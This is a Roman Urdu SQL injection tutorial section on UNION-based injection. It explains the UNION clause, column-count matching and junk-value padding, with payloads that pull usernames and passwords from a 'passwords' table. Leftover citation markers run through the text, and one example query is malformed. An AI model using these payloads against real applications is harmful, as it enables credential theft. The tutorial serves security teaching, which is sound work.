### Union Clause (Section 11 / 17)
Ab tak hum sirf original query ki logic ko badal kar OR operator aur comments ke zariye authentication bypass kar rahe thay. Lekin SQL injection ki aik aur qism yeh hai ke hum poori nayi SELECT query inject kar dein jo original query ke saath chale. Is section mein MySQL ke UNION clause ke zariye **SQL Union Injection** dikhayi gayi hai.
### Union
Union injection seekhne se pehle SQL ke UNION clause ko samajhna zaroori hai. UNION clause multiple SELECT statements ke results ko jor kar aik output banata hai. Is ka matlab yeh hai ke UNION injection ke zariye hum poore DBMS ke mukhtalif tables aur databases se data SELECT aur dump kar saktay hain. Sample database mein UNION operator ki misaal dekhte hain. Pehle ports table ka data dekho:
```sql
mysql> SELECT * FROM ports;
+-------+-----------+
| code  | city      |
+-------+-----------+
| CN SHA| Shanghai  |
| SG SIN| Singapore |
| 22-21 | Shenzhen  |
+-------+-----------+
3 rows in set (0.00 sec)
```[span_7](start_span)[span_7](end_span)

Ab `ships` table ka output dekho:

```sql
mysql> SELECT * FROM ships;
+----------+----------+
| Ship     | city     |
+----------+----------+
| Morrison | New York |
+----------+----------+
1 row in set (0.00 sec)
```[span_8](start_span)[span_8](end_span)

Ab dono results ko jorne ke liye `UNION` istemal karte hain:

```sql
mysql> SELECT * FROM ports UNION SELECT * FROM ships;
+----------+-----------+
| code     | city      |
+----------+-----------+
| CN SHA   | Shanghai  |
| SG SIN   | Singapore |
| Morrison | New York  |
| 22-21    | Shenzhen  |
+----------+-----------+
4 rows in set (0.00 sec)
```[span_9](start_span)[span_9](end_span)

Jaisa ke nazar aa raha hai, `UNION` ne dono `SELECT` statements ka output mila kar aik table bana diya — `ports` aur `ships` ki rows aik 4-row output mein aa gayin, jin mein kuch rows `ports` ki hain aur kuch `ships` ki[span_10](start_span)[span_10](end_span).

**Note:** Tamam positions par select kiye gaye columns ke data types aik jaise hone chahiyen[span_11](start_span)[span_11](end_span).

---

### Even Columns

`UNION` statement sirf un `SELECT` statements par kaam kar sakti hai jin mein columns ki tadaad barabar ho[span_12](start_span)[span_12](end_span). Agar hum mukhtalif columns wali do queries ko `UNION` karne ki koshish karein, to yeh error aata hai:

```sql
mysql> SELECT city FROM ports UNION SELECT * FROM ships;
ERROR 1222 (21000): The used SELECT statements have a different number of columns
```[span_13](start_span)[span_13](end_span)

Upar wali query mein error is liye aaya kyunkay pehli `SELECT` aik column return karti hai aur doosri `SELECT` do columns[span_14](start_span)[span_14](end_span). Jab dono queries ke columns barabar hon, tab hum `UNION` operator se doosre tables aur databases ka data nikaal saktay hain[span_15](start_span)[span_15](end_span).

Misaal ke taur par, agar query yeh ho:

```sql
SELECT * FROM products WHERE product_id = 'user_input'
```[span_16](start_span)[span_16](end_span)

To hum input mein `UNION` query inject kar saktay hain taake doosre table ki rows wapas aayein:

```sql
SELECT * from products where product_id = '1' UNION SELECT username, password from passwords
```[span_17](start_span)[span_17](end_span)

Yeh query `passwords` table se `username` aur `password` entries return karegi — is farz ke saath ke `products` table mein do columns hain[span_18](start_span)[span_18](end_span).

---

### Un-even Columns

Aksar hamain pata chalega ke original query mein utne columns nahi hotay jitne hamari execute ki jane wali SQL query mein hotay hain, is liye hamain workaround karna parta hai[span_19](start_span)[span_19](end_span). Misaal ke taur par, agar hamain sirf aik column `SELECT` karna ho, to baqi zaroori columns mein hum junk data rakh saktay hain taake `UNION` ke waqt total columns original query ke barabar rahein[span_20](start_span)[span_20](end_span).

Misaal ke taur par, hum junk data ke taur par koi bhi string use kar saktay hain, aur query us column ke output mein wahi string return karegi[span_21](start_span)[span_21](end_span). Agar hum `"junk"` string ke saath `UNION` karein, to `SELECT` query `SELECT "junk" from passwords` banegi jo hamesha `junk` return karegi[span_22](start_span)[span_22](end_span). Hum numbers bhi use kar saktay hain; misaal ke taur par `SELECT 1 from passwords` hamesha `1` return karegi[span_23](start_span)[span_23](end_span).

**Note:** Doosre columns ko junk data se bharte waqt yeh yaqeeni banana zaroori hai ke data type column ki data type se match kare, warna query error degi[span_24](start_span)[span_24](end_span). Aasani ke liye hum numbers ko junk data ke taur par use karenge, jo aage chal kar payloads ki positions track karne mein bhi kaam aayenge[span_25](start_span)[span_25](end_span).

**Tip:** Advanced SQL injection mein hum baqi columns bharne ke liye seedha `'NULL'` bhi use kar saktay hain, kyunkay `'NULL'` tamam data types ke saath fit aata hai[span_26](start_span)[span_26](end_span).

Upar wali misaal mein `products` table ke do columns hain, is liye hamain do columns ke saath `UNION` karna hoga[span_27](start_span)[span_27](end_span). Agar hamain sirf aik column (maslan `username`) chahiye, to `username, 2` likhna hoga taake columns ki tadaad barabar rahe:

```sql
SELECT * from products where product_id = '1' UNION SELECT username, 2 from passwords
```[span_28](start_span)[span_28](end_span)

Agar original query ke table mein zyada columns hon, to baqi columns poore karne ke liye aur numbers barhane honge[span_29](start_span)[span_29](end_span). Misaal ke taur par, agar original query ne chaar columns wale table par `SELECT` kiya ho, to hamari `UNION` injection yeh hogi:

```sql
UNION SELECT username, 2, 3, 4 from passwords
```[span_30](start_span)[span_30](end_span)

Yeh query yeh output degi:

```sql
mysql> SELECT * from products where product_id UNION SELECT username, 2, 3, 4 from passwords-- '
+-----------+-----------+-----------+-----------+
| product_1 | product_2 | product_3 | product_4 |
+-----------+-----------+-----------+-----------+
| admin     | 2         | 3         | 4         |
+-----------+-----------+-----------+-----------+
```[span_31](start_span)[span_31](end_span)

Jaisa ke nazar aa raha hai, `UNION SELECT username from passwords` ka matlooba output pehle column mein aaya, jabke numbers ne baqi columns bhar diye[span_32](start_span)[span_32](end_span).

```
